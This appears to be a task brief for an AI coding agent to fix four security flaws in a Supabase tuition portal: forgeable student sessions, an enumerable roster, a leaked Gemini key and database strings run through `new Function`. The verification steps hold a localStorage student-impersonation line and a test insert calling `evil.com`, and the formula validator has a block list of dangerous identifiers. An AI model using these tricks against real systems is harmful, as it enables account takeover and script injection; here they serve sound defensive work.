# Security Fixes for da-tuition-portal

## Project context

This folder is a React + Vite + Supabase tuition-centre dashboard (NSW high-school math). It has admin, teacher, parent, and student roles. The codebase has been live with real students for some period. A code review surfaced four critical security issues that need to be fixed in coordinated order. Your job is to fix them.

## The four issues, in order of dependency

### 1. Students have no real Supabase Auth session (foundational — fix first)

**What's broken:**
- `src/LoginScreen.jsx` calls a Postgres RPC `verify_student_login(p_student_id, p_password)` to check the student's password.
- On success, the client just calls `onLogin("student", id)` and sets local React state — **no Supabase auth session is ever created for the student**.
- `src/App.jsx` (lines ~171–178) "restores" student sessions by reading a `da_student_session` entry from localStorage with no signature or verification — anyone can `localStorage.setItem("da_student_session", JSON.stringify({studentId: "ANY_ID"}))` and impersonate that student.
- Because students never have an authenticated `auth.uid()`, RLS policies on `profiles`, `student_results`, `student_goals`, `topic_mastery`, `class_records`, `qotd_attempts`, `student_access_grants`, etc. have to either (a) allow anon access (catastrophic) or (b) trust whatever student_id the client passes (trivially bypassed by a malicious client).

**The fix (this is the chosen approach — do not deviate):**
Give each student a real Supabase Auth user keyed off a synthetic email of the form `${student_id}@students.datuition.local`. The synthetic email is never shown to students; they continue to log in with their student ID + password as today.

**Server-side work (write SQL the user runs in the Supabase dashboard):**
- Add a one-time migration that backfills `auth.users` for every existing row in `public.profiles`:
  - Use `auth.admin_create_user(...)` or insert directly into `auth.users` with a bcrypt-hashed temporary password.
  - Either reuse the existing password hash from `profiles.password_hash` if it's bcrypt-compatible, OR generate a random temporary password per student that the admin can hand out / force-reset on first login.
  - Link the new auth user to the profile: add a `profiles.auth_user_id uuid references auth.users(id) unique` column. Backfill it.
- Update the RPC `verify_student_login` to be deprecated / removed (the client now uses `supabase.auth.signInWithPassword` directly).
- **Rewrite RLS policies** on every student-facing table to use `auth.uid()` joined to `profiles.auth_user_id`:
  - `profiles`: students can `SELECT` and `UPDATE` only their own row (where `auth_user_id = auth.uid()`). Tutors can `SELECT` their assigned students (via `tutor_student_enrollments` join). Admins can do everything. Parents can `SELECT` their child's row via `parent_profiles`.
  - `student_results`, `student_goals`, `topic_mastery`, `qotd_attempts`, `student_access_grants`: same pattern — students see/modify only rows where the `student_id` belongs to their own profile.
  - `class_records`: students can `SELECT` their own; only tutors/admins can `INSERT`/`UPDATE`/`DELETE`.
  - `live_exams`, `exam_papers`, `questions`: admins/teachers can write; students can `SELECT` (with the appropriate filters via `student_access_grants`).
  - `staff_roles`, `pending_tutors`, `app_settings`, `parent_profiles`: lock down to admins only for writes; tighten reads (notably `app_settings.tutor_invite_code` — currently readable by anon; restrict to admins and have the invite-code check happen in a SECURITY DEFINER RPC).
- Write a brand-new RPC `student_id_for_auth_uid(p_uid uuid) returns text` (SECURITY DEFINER, locked-down) so the client can resolve its own student_id from the Supabase session if needed.

**Client-side work:**
- `src/LoginScreen.jsx`:
  - Rewrite `handleStudentLogin` to call `supabase.auth.signInWithPassword({ email: `${id.trim()}@students.datuition.local`, password: studentPassword })`. On success call `onLogin("student", id.trim())`.
  - Keep the error messages deliberately ambiguous ("Incorrect student ID or password") to avoid leaking which student IDs exist.
- `src/App.jsx`:
  - **Delete the localStorage `da_student_session` path entirely** (lines ~171–178 and ~187–189 and ~199). Real Supabase auth handles persistence via its own secure cookie/localStorage. Do not write the student_id to localStorage under any key.
  - Rewrite the session-restore `useEffect` so that on `supabase.auth.getSession()` it checks staff_roles → parent_profiles → profiles (by `auth_user_id`) in that order to determine role. The student case now hits the same auth path as the other roles.
  - `handleLogout` simplifies to always call `supabase.auth.signOut()` (no localStorage cleanup needed).
- `src/ChangePasswordModal.jsx`: already uses `supabase.auth.updateUser({ password })` — this will now work for students too. Verify no changes needed.
- **First-login password change:** detect `profiles.must_change_password = true` (add this column in the migration, default `true` for backfilled students) and force the password-change modal before any other UI loads.

**Migration plan to give the user:**
Write two SQL files: `migrations/001_student_auth_backfill.sql` (creates the auth users + adds the column + sets temporary passwords) and `migrations/002_rls_policies.sql` (rewrites every relevant RLS policy). Give the user a third file `migrations/003_drop_old_rpc.sql` to run *after* confirming the new login works for all students. Plus a one-page README explaining the rollout: run 001 → deploy client → have all students log in once and change their passwords → run 003.

### 2. The student roster is publicly enumerable

**What's broken:**
- `src/StudentDashboard.jsx` (`LeaderboardView.handleAdd`, ~line 860) does `supabase.from("profiles").select("student_id")` to find a codename match — pulls the entire student roster client-side.
- `src/AdminAnalytics.jsx` does the same kind of broad profile query.
- With profiles RLS open to anon (issue #1), any unauthenticated visitor can dump the entire student roster.
- Even after #1, the leaderboard feature needs to function without exposing the full roster to every student.

**The fix:**
- After #1's RLS rewrite, `profiles` SELECT for students is restricted to their own row. The leaderboard needs a different path.
- Add a `profiles.codename text unique` column. Backfill it server-side using a deterministic generator (same djb2 hash as today's `getCodename` in `StudentDashboard.jsx`), but **with collision detection** — if the generated codename already exists, append a suffix until unique. This also fixes the codename-collision bug (current client-side hash collides past ~280 students).
- New RPC `get_leaderboard(p_scope text)` (SECURITY DEFINER, returns rows of `{codename, mmr, is_me}`). Returns the full class for `p_scope = 'class'`. Joins `topic_mastery` server-side to compute MMR. Never returns `student_id`.
- New RPC `find_student_by_codename(p_codename text)` returns the matching student's `student_id` (or null) — used by the "Add rival" feature. The caller still needs the ID to persist the friendship server-side.
- Move the rivals list out of localStorage into a new `student_rivals` table (`student_id text, rival_student_id text, primary key (student_id, rival_student_id)`) with RLS allowing students to read/write only rows where `student_id` is their own. This also fixes the "rivals list disappears on a new device" issue (a separate bug from my earlier review).
- Update `LeaderboardView` and the `getCodename` helper:
  - `getCodename` becomes a server-side lookup (from the profile's `codename` column), not a client-side hash. Cache codenames in component state.
  - `loadClass`, `loadRivals`, `handleAdd`, `removeFriend` all go through the new RPCs + new table.

### 3. The Gemini API key is bundled into the client

**What's broken:**
- `src/QuestionEngine.jsx`'s `handleAIGenerate` (the Auto-Parameterizer, ~line 577) calls `https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent?key=${apiKey}` directly from the browser using `import.meta.env.VITE_GEMINI_API_KEY`.
- All `VITE_*` env vars are inlined into the production JS bundle. Anyone can view-source / network-tab the deployed site, extract the key, and bill the Google account.

**The fix:**
- A `generate-questions` Supabase Edge Function already exists and is called by `runGenerate` in the same file — follow that pattern.
- Write a new Edge Function `parameterize-question` that accepts `{ source: string, image_base64?: string, image_mime?: string, mode: "parameterize" | "static" }`, calls Gemini server-side using `Deno.env.get("GEMINI_API_KEY")`, and returns the parsed JSON.
- Rewrite `handleAIGenerate` to base64-encode the image client-side and call `supabase.functions.invoke("parameterize-question", { body: {...} })`. No direct Google API call from the client.
- Remove `VITE_GEMINI_API_KEY` from `.env.example` and add a comment instructing the user to set `GEMINI_API_KEY` as a Supabase Edge Function secret (`supabase secrets set GEMINI_API_KEY=...`).
- The user must rotate the existing key in Google Cloud Console after the change is deployed (assume it's compromised — it's been in the bundle).

### 4. `new Function(...)` evaluates DB strings on every student device

**What's broken:**
- `evalFormula` / `normalizeFormula` / `evalPreview` in `QuestionEngine.jsx`, `StudentQuiz.jsx`, `FreePractice.jsx`, `ReviewMode.jsx`, `FlashcardMode.jsx`, `QuestionOfTheDay.jsx`, and the equivalence checker in `src/lib/checkAnswer.js` all do `new Function(...names, "return " + formula)(...vals)` against strings pulled from the `questions` table.
- If anyone gains write access to that table — compromised admin password, malicious tutor that gets approved, SQL injection elsewhere — they can ship arbitrary JS to every student's browser (steal session tokens, redirect to phishing, exfiltrate data).
- After fix #1, the threat surface narrows but doesn't disappear — a compromised tutor account is still very high-value.

**The fix — defense in depth, two layers:**

*Layer 1: Server-side validation before any formula is stored.*
- Add a `validate_question_formula(p_formula text) returns boolean` Postgres function. It must reject any formula containing:
  - The substrings `Function`, `eval`, `import`, `require`, `globalThis`, `window`, `document`, `localStorage`, `sessionStorage`, `fetch`, `XMLHttpRequest`, `WebSocket`, `Worker`, `postMessage`, `parent.`, `top.`, `self.`, `process.`, `child_process`, `__proto__`, `constructor`, `prototype`.
  - Any character outside `[A-Za-z0-9_+\-*/().,${}\\^<>=!&|?:'"`\[\]\s{}\\]` (be permissive enough to allow LaTeX backslash commands, template-literal interpolation, and string answers, but reject control characters and brackets that aren't paired).
- Add a trigger on `questions` (`BEFORE INSERT OR UPDATE`) that calls `validate_question_formula` on `logic` and on every `dists[*].formula` (loop in plpgsql). Reject the write if any fails.
- Mirror the same validation in TypeScript/JS as `src/lib/validateFormula.js` and call it client-side in `handleSaveToBank`, `handleBulkImport`, `handleCsvImport`, `addToQueue`, and any other code path that writes formulas — surface a clear error to the tutor instead of letting the server reject.

*Layer 2: Client-side sandboxing of evaluation.*
- Install `mathjs` (likely already installed via the short-answer feature — verify).
- Write a new `src/lib/evalFormula.js` (single canonical implementation replacing the duplicates across StudentQuiz, FreePractice, etc.) that:
  - Parses the formula's template-literal structure (the existing `${...}` blocks and `{{var}}` placeholders) using a hand-rolled parser, not `new Function`.
  - Evaluates each `${...}` expression with `math.evaluate(expr, scope)` where `scope` is the variable map. Math.js is sandboxed — it cannot reach DOM, fetch, or globals.
  - Concatenates the literal segments and the evaluated expressions to produce the final string/number.
- Replace every call site of the duplicated `evalFormula` (and `normalizeFormula`, `evalPreview`, `sampleAnswerStr`) with imports from `src/lib/evalFormula.js`. Audit: `QuestionEngine.jsx`, `StudentQuiz.jsx`, `FreePractice.jsx`, `ReviewMode.jsx`, `FlashcardMode.jsx`, `QuestionOfTheDay.jsx`, `src/lib/checkAnswer.js`.
- The math.js evaluator must support every operator and function the existing formulas use. Audit the question bank first (read a sample of `logic` and `dists.formula` values from the live DB via the Supabase dashboard) so you know what surface to cover. Common ones: `+ - * / ^`, `Math.sqrt`, `Math.abs`, `Math.pow`, `Math.log`, `Math.PI`, `Math.E`, parentheses, comparisons, ternaries. Math.js maps most of these (`sqrt`, `abs`, `pow`, `log`, `pi`, `e`); the bigger lift is detecting and rewriting `Math.foo(...)` → `foo(...)` before passing to math.js.

## What NOT to do
- **Don't deploy fixes 2–4 before fix 1 is fully live.** The RLS rewrites in #1 are foundational; without them, RPC restrictions in #2 can be bypassed.
- **Don't drop the old `verify_student_login` RPC until you've confirmed every student has logged in successfully on the new system.** Keep both code paths working during transition, gated by a feature flag if you want to be cautious.
- **Don't change the visible UX** — students still type "student ID + password" on the login screen; the synthetic email is invisible.
- **Don't run migrations yourself.** Output SQL files for the user to review and apply via the Supabase dashboard. Never use `supabase db push` or similar from your environment.
- **Don't rotate the Gemini key yourself** — instruct the user to do it after deployment.
- **Don't restructure unrelated code** while you're in here. Surgical changes only. The duplicated helpers (`normalizeMath`, `calcMMR`, etc.) are a known issue but out of scope for this work — only the formula-eval duplication gets touched (because fix #4 requires it).
- **Don't add TypeScript, refactor to React Query, or change the routing.** Out of scope.

## Before you start

Use the **AskUserQuestion** tool to confirm:
1. Can existing students' `profiles.password_hash` values be reused as the bcrypt hash on the new `auth.users` row (i.e. is the existing hash already bcrypt with Supabase-compatible cost factor 10)? If not, the migration generates fresh random temporary passwords and the user emails them out / hands them to tutors.
2. The synthetic email domain — `@students.datuition.local` is a suggestion; the user may want a real domain they control (in case they later want password resets via email). Confirm before hardcoding.
3. Whether to keep the old `verify_student_login` RPC working in parallel during transition (recommended) or do a hard cutover.
4. Whether to enforce a minimum password length on the new auth flow (Supabase default is 6 — the user may want 8+).

Then read these files end-to-end before writing code (use `offset`/`limit` pagination — they're long):
- `src/App.jsx` (auth flow, session restore)
- `src/LoginScreen.jsx` (student login, tutor registration)
- `src/QuestionEngine.jsx` (Gemini calls, formula evaluation, bulk import)
- `src/StudentDashboard.jsx` (LeaderboardView, friends in localStorage, codename hash)
- `src/StudentQuiz.jsx`, `src/FreePractice.jsx`, `src/ReviewMode.jsx`, `src/FlashcardMode.jsx`, `src/QuestionOfTheDay.jsx` (all the duplicate `evalFormula` / `normalizeFormula` implementations)
- `src/lib/checkAnswer.js` (also uses `new Function`)
- `src/ChangePasswordModal.jsx`
- `src/supabaseClient.js`
- `src/AdminAnalytics.jsx`, `src/ParentDashboard.jsx`, `src/TutorStudentProfile.jsx` (need RLS-aware queries after #1)

Also ask the user for: (a) a sample of 20–30 real rows from `questions` (the `logic` and `dists` fields specifically), so you know what shape formulas to support in the new evaluator; (b) confirmation that they can run SQL migrations and deploy Edge Functions themselves via the Supabase dashboard.

## Suggested implementation order
1. AskUserQuestion clarifications + file reads + formula sample.
2. **Fix #1 SQL first.** Write `001_student_auth_backfill.sql` and `002_rls_policies.sql`. Hand to user. Walk through each policy in the final summary.
3. **Fix #1 client.** Rewrite `LoginScreen.handleStudentLogin`, gut the localStorage student-session path from `App.jsx`, add the first-login password-change flow to `ChangePasswordModal`. Smoke-test locally with a backfilled test student.
4. Have the user deploy + verify every student can log in. **Do not proceed until this is confirmed.**
5. **Fix #2.** Add `codename` column + `student_rivals` table + `get_leaderboard` + `find_student_by_codename` RPCs (separate SQL file `004_leaderboard.sql`). Update `LeaderboardView` client-side.
6. **Fix #3.** Write the `parameterize-question` Edge Function (Deno + TypeScript, in `supabase/functions/parameterize-question/index.ts`). Update `handleAIGenerate`. Update `.env.example`.
7. **Fix #4.** Write `validate_question_formula` Postgres function + trigger (SQL file `005_formula_validation.sql`). Write `src/lib/validateFormula.js` and `src/lib/evalFormula.js`. Replace every duplicate. Make sure existing questions still evaluate (run the eval against the formula sample from step 1).
8. Run `003_drop_old_rpc.sql` only after all of the above is in production for a week and metrics confirm zero fallback-login attempts.
9. Verification pass (below).

## Verification
- **Fix #1:** Try `localStorage.setItem("da_student_session", JSON.stringify({studentId: "REAL_ID"})); location.reload()`. Confirm this no longer logs anyone in. Log in as a real student normally; confirm `await supabase.auth.getUser()` returns a valid user. Try `await supabase.from('student_results').select('*').eq('student_id', 'OTHER_STUDENT_ID')` from a student session — must return zero rows.
- **Fix #2:** From a student session, try `await supabase.from('profiles').select('student_id')` — must return only one row (their own). The leaderboard still works (shows class codenames + MMR). Add a rival by codename — works. Sign in from a second device — rivals list is preserved.
- **Fix #3:** Search the deployed JS bundle for the literal string `generativelanguage.googleapis.com` and for the API key value — neither must appear. The Auto-Parameterizer still works via the Edge Function.
- **Fix #4:** Try to `INSERT INTO questions(..., logic, ...) VALUES (..., 'fetch("https://evil.com")', ...)` via the Supabase SQL editor — must be rejected by the trigger. Try saving a question with that formula via the admin builder — must show a client-side validation error. Existing legitimate questions still render and grade correctly. Run `npm run build` and `npm run lint`.
- **Regression:** Every existing student can still log in, see their MMR, take a quiz, see their history. Every existing tutor can still manage their students, build questions, run exams. Parents can still view their child's dashboard. The short-answer feature (if already deployed) still works.

## Final summary the agent must produce
- List of every file changed.
- All SQL migrations (in order) the user must run, with a one-line description each.
- The Edge Function source code + deploy instructions (`supabase functions deploy parameterize-question` + `supabase secrets set GEMINI_API_KEY=...`).
- Manual operational steps: rotate the leaked Gemini key in Google Cloud Console, communicate temporary passwords to students (or email them to change), confirm every student has logged in before dropping the old RPC.
- Any known limitations or follow-up work (e.g. "still need to migrate localStorage term-dates to DB", "codename column needs unique index added in a follow-up").
